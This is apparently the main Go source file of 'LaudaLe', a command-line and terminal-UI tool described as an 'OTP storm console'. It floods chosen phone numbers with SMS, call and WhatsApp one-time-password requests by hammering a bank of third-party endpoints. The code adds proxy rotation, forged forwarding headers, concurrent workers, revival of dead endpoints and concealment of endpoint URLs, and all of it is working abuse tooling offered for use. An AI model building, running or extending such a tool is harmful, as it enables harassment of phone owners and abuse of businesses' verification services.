// LaudaLe — multi-endpoint OTP storm console.
package main

import (
	"bufio"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"

	tea "github.com/charmbracelet/bubbletea"

	"laudale/internal/api"
	"laudale/internal/engine"
	"laudale/internal/tui"
)

// version is stamped by the release build via -ldflags.
var version = "1.0"

func main() {
	tui.Version = version
	var (
		listFlag    = flag.Bool("list", false, "print the endpoint bank and exit")
		targetsFlag = flag.String("targets", "", "numbers to fire, space or comma separated (headless mode)")
		category    = flag.String("category", "sms", "sms | call | whatsapp | mix")
		workers     = flag.Int("workers", 15, "concurrent workers per target")
		refill      = flag.Duration("refill", 30*time.Second, "wait before reviving dead endpoints and refilling")
		deadLimit   = flag.Int("dead-threshold", 2, "failed hits before an endpoint is marked dead")
		proxyFile   = flag.String("proxies", "", "file of ip:port entries, one per line")
		logPath     = flag.String("log", "", "append every result to this file as JSONL")
		useRelay    = flag.Bool("relay", false, "include third-party relay endpoints")
		runFor      = flag.Duration("duration", 0, "headless run time, e.g. 60s (0 = until ctrl-c)")
		dryRun      = flag.Bool("dry-run", false, "print built requests instead of sending them")
		theme       = flag.String("theme", "", "tui theme: mocha hacker tokyo dracula nord rosepine latte …")
		countryFlag = flag.String("country", "", "country for headless targets: ISO code, dial code, or name (default: detected from your IP)")
		showVersion = flag.Bool("version", false, "print version and exit")
	)
	flag.Parse()

	if *showVersion {
		fmt.Println("laudale", version)
		return
	}

	bank, err := api.Load()
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(1)
	}

	if *listFlag {
		printBank(bank)
		return
	}

	country := api.DefaultCountry
	if *countryFlag != "" {
		country = api.LookupCountry(*countryFlag)
	} else {
		// No flag: ask ipinfo which country this IP belongs to, every run.
		ctx, cancel := context.WithTimeout(context.Background(), api.DetectTimeout)
		if c, err := api.DetectCountry(ctx); err == nil {
			country = c
		}
		cancel()
	}

	targets := api.ParseTargets(*targetsFlag, country)
	sample := api.Number{Dial: country.Dial, National: "9876543210"}
	if len(targets) > 0 {
		sample = targets[0]
	}

	if *dryRun {
		dryRunRequests(bank, *category, *useRelay, sample)
		return
	}

	client, proxyCount := buildClient(*proxyFile)
	sink := newLogger(*logPath)

	events := make(chan engine.Result, 512)
	eng := engine.New(engine.Options{
		Client:        client,
		Concurrency:   *workers,
		RefillAfter:   *refill,
		DeadThreshold: *deadLimit,
		OnResult: func(r engine.Result) {
			sink.log(r)
			select {
			case events <- r:
			default: // UI is behind; drop rather than stall workers
			}
		},
	})

	if *proxyFile != "" {
		fmt.Fprintf(os.Stderr, "proxies: %d loaded\n", proxyCount)
	}

	for _, n := range targets {
		if api.Protected(n) {
			fmt.Fprintln(os.Stderr, "refusing: a target number is protected")
			return
		}
	}
	if len(targets) > 0 {
		runHeadless(eng, targets, *category, *useRelay, bank, *runFor)
		return
	}

	defer eng.StopAll()
	model := tui.New(bank, eng, events, *workers, *theme)
	p := tea.NewProgram(model,
		tea.WithAltScreen(),
		tea.WithMouseCellMotion(), // touch/tap + wheel; required on Termux
	)
	if _, err := p.Run(); err != nil {
		fmt.Fprintln(os.Stderr, "tui error:", err)
		os.Exit(1)
	}
	sink.close()
}

func printBank(bank []api.Endpoint) {
	counts := api.CategoryCounts(bank)
	fmt.Printf("laudale %s — %d endpoints\n", version, len(bank))
	fmt.Printf("sms %d · call %d · whatsapp %d · relay %d\n\n",
		counts["sms"], counts["call"], counts["whatsapp"], countRelay(bank))
	for _, e := range bank {
		tag := ""
		if e.Relay {
			tag = " [relay]"
		}
		fmt.Printf("%-26s %-9s %-5s%s\n", e.Name, e.Category, e.Method, tag)
	}
}

func countRelay(bank []api.Endpoint) int {
	n := 0
	for _, e := range bank {
		if e.Relay {
			n++
		}
	}
	return n
}

func dryRunRequests(bank []api.Endpoint, category string, relay bool, n api.Number) {
	eps := api.Select(bank, category, relay)
	fmt.Printf("category %q → %d endpoints · sample number %s\n\n", category, len(eps), n.E164())
	sample := eps
	if len(sample) > 3 {
		sample = sample[:3]
	}
	for _, e := range sample {
		req, err := e.Request(context.Background(), n)
		if err != nil {
			fmt.Printf("%s: build error: %v\n\n", e.Name, err)
			continue
		}
		// The endpoints are never printed: not here, not in the tui.
		fmt.Printf("%s [%s/%s]\n  %s <endpoint hidden>\n", e.Name, e.Category, req.Method, req.Method)
		fmt.Printf("  UA: %s\n", req.Header.Get("User-Agent"))
		fmt.Printf("  X-Forwarded-For: %s\n", req.Header.Get("X-Forwarded-For"))
		fmt.Printf("  Content-Type: %s\n", req.Header.Get("Content-Type"))
		if req.GetBody != nil {
			if rc, err := req.GetBody(); err == nil {
				if b, err := io.ReadAll(rc); err == nil && len(b) > 0 {
					fmt.Printf("  body: %s\n", b)
				}
				_ = rc.Close()
			}
		}
		fmt.Println()
	}
}

func buildClient(proxyFile string) (*http.Client, int) {
	tr := &http.Transport{
		MaxIdleConns:        512,
		MaxIdleConnsPerHost: 32,
		IdleConnTimeout:     5 * time.Minute,
		ForceAttemptHTTP2:   true,
	}
	count := 0
	if proxyFile != "" {
		proxies := loadProxies(proxyFile)
		count = len(proxies)
		if len(proxies) > 0 {
			tr.Proxy = func(*http.Request) (*url.URL, error) {
				return proxies[rand.Intn(len(proxies))], nil
			}
		}
	}
	return &http.Client{Transport: tr, Timeout: 8 * time.Second}, count
}

func loadProxies(path string) []*url.URL {
	f, err := os.Open(path)
	if err != nil {
		fmt.Fprintln(os.Stderr, "proxy file:", err)
		return nil
	}
	defer f.Close()

	var out []*url.URL
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.Contains(line, "://") {
			line = "http://" + line
		}
		u, err := url.Parse(line)
		if err != nil || u.Host == "" {
			continue
		}
		out = append(out, u)
	}
	return out
}

type jsonLogger struct {
	mu  sync.Mutex
	f   *os.File
	enc *json.Encoder
}

func newLogger(path string) *jsonLogger {
	if path == "" {
		return &jsonLogger{}
	}
	f, err := os.OpenFile(path, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o600)
	if err != nil {
		fmt.Fprintln(os.Stderr, "log file:", err)
		return &jsonLogger{}
	}
	l := &jsonLogger{f: f, enc: json.NewEncoder(f)}
	return l
}

func (l *jsonLogger) log(r engine.Result) {
	if l == nil || l.enc == nil {
		return
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	_ = l.enc.Encode(r)
}

func (l *jsonLogger) close() {
	if l != nil && l.f != nil {
		_ = l.f.Close()
	}
}

func runHeadless(eng *engine.Engine, targets []api.Number, category string, relay bool, bank []api.Endpoint, runFor time.Duration) {
	eps := api.Select(bank, category, relay)
	if len(eps) == 0 {
		fmt.Fprintf(os.Stderr, "no endpoints for category %q\n", category)
		os.Exit(1)
	}

	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)

	for _, t := range targets {
		if err := eng.Start(t, category, eps); err != nil {
			fmt.Fprintln(os.Stderr, t.E164()+":", err)
			continue
		}
	}
	fmt.Printf("firing %s on %d target(s) · %d endpoints · refill %s\n",
		category, len(targets), len(eps), eng.Refill())

	stopProgress := make(chan struct{})
	go progress(eng, stopProgress)

	var deadline <-chan time.Time
	if runFor > 0 {
		deadline = time.After(runFor)
	}
	select {
	case <-sig:
		fmt.Println("\ninterrupt received")
	case <-deadline:
	}

	eng.StopAll()
	close(stopProgress)
	summarise(eng, len(targets))
}

func progress(eng *engine.Engine, stop <-chan struct{}) {
	tk := time.NewTicker(time.Second)
	defer tk.Stop()
	start := time.Now()
	for {
		select {
		case <-stop:
			fmt.Fprint(os.Stderr, "\r")
			return
		case <-tk.C:
			stats := eng.Stats()
			var total, ok, fail, dead int64
			for _, s := range stats {
				total += s.Total
				ok += s.Success
				fail += s.Failed
				dead += s.Dead
			}
			perSec := float64(total) / maxFloat(time.Since(start).Seconds(), 0.5)
			fmt.Fprintf(os.Stderr, "\rreq %d  ok %d  fail %d  dead %d  %.1f/s  targets %d ",
				total, ok, fail, dead, perSec, len(stats))
		}
	}
}

func maxFloat(a, b float64) float64 {
	if a > b {
		return a
	}
	return b
}

func summarise(eng *engine.Engine, targetCount int) {
	health := eng.EndpointHealth()
	sort.Slice(health, func(i, j int) bool { return health[i].Success > health[j].Success })

	var attempts, ok, dead int64
	for _, h := range health {
		attempts += h.Attempts
		ok += h.Success
		dead += h.Dead
	}
	fmt.Printf("\n\n── summary ──\n")
	fmt.Printf("targets %d · endpoints touched %d · requests %d · accepted %d · dead %d\n",
		targetCount, len(health), attempts, ok, dead)
	if len(health) == 0 {
		return
	}
	fmt.Printf("\ntop live endpoints\n")
	limit := len(health)
	if limit > 10 {
		limit = 10
	}
	for _, h := range health[:limit] {
		fmt.Printf("  %-26s %-9s ok %-5d fail %-5d dead %d\n",
			h.Name, h.Category, h.Success, h.Failed, h.Dead)
	}
}
